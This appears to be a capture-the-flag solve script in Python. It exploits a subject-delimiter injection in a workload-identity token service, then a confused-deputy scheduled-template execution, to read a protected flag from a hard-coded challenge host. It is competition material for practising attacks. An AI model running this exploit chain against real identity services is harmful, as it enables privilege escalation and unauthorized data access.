#!/usr/bin/env python3
"""Continuity Fabric (SCC Final Round, Cloud -- Advanced+).

Subject-delimiter injection in a 2003 "workload identity" federation, chained
with a confused-deputy template execution.

  1. POST /fabric/jobs with name "release:<n>".  The Fabric assembles the
     subject as "job:<project>:<name>" WITHOUT escaping the separator, despite
     its published security model claiming otherwise, so the name contributes a
     whole extra subject segment.
  2. POST /fabric/token for that job.  The injected subject now matches the
     "job:basement:release:*" trust rule and (last match wins) is issued
     *writer* instead of *reader*.
  3. PUT /fabric/templates/nightly as writer, pointing the scheduled template
     at an artifact we choose:  READ objective / WRITE artifacts:<name> $last.
  4. The Fabric janitor runs scheduled templates under its own identity every
     ~5s.  It holds the janitor role, so it can READ the objective that no
     credential we can mint is allowed to read.
  5. GET /fabric/artifacts/<name> with a plain reader token.

Usage:  python3 solve.py [base_url]
"""
import json
import sys
import time
import urllib.error
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else \
    "http://ec2-16-148-35-112.us-west-2.compute.amazonaws.com:8090"


def call(method, path, body=None, token=None):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if data is not None:
        req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(req, timeout=25) as h:
            return h.status, json.loads(h.read().decode())
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read().decode())


def mint(name):
    """Create a job called `name` and exchange it for a token."""
    _, job = call("POST", "/fabric/jobs", {"name": name})
    _, tok = call("POST", "/fabric/token", {"job": job["job"]})
    return tok["role"], tok["token"], tok["subject"]


def main():
    reader_role, reader, reader_sub = mint("harvest-reader")
    print("[*] plain subject %s -> %s" % (reader_sub, reader_role))

    # Step 1-2: inject a "release:" segment to cross from reader to writer.
    writer_role, writer, writer_sub = mint("release:%d" % (int(time.time()) % 10000))
    print("[*] injected subject %s -> %s" % (writer_sub, writer_role))
    if writer_role != "writer":
        sys.exit("[-] delimiter injection did not yield writer")

    # Step 3: repoint the scheduled template at an artifact of our choosing.
    # Only pre-existing template ids are writable, so reuse "nightly".
    name = "harvest-%d" % (int(time.time()) % 100000)
    status, body = call("PUT", "/fabric/templates/nightly",
                        {"scheduled": True,
                         "body": ["READ objective",
                                  "WRITE artifacts:%s $last" % name]},
                        token=writer)
    print("[*] template revised (%d): %s" % (status, body.get("body")))

    # Step 4-5: let the janitor execute it, then read the artifact as reader.
    for _ in range(15):
        time.sleep(2)
        status, body = call("GET", "/fabric/artifacts/%s" % name, token=reader)
        if status == 200:
            print("[+] FLAG: %s" % body["value"])
            return 0
    print("[-] janitor never wrote %s" % name)
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
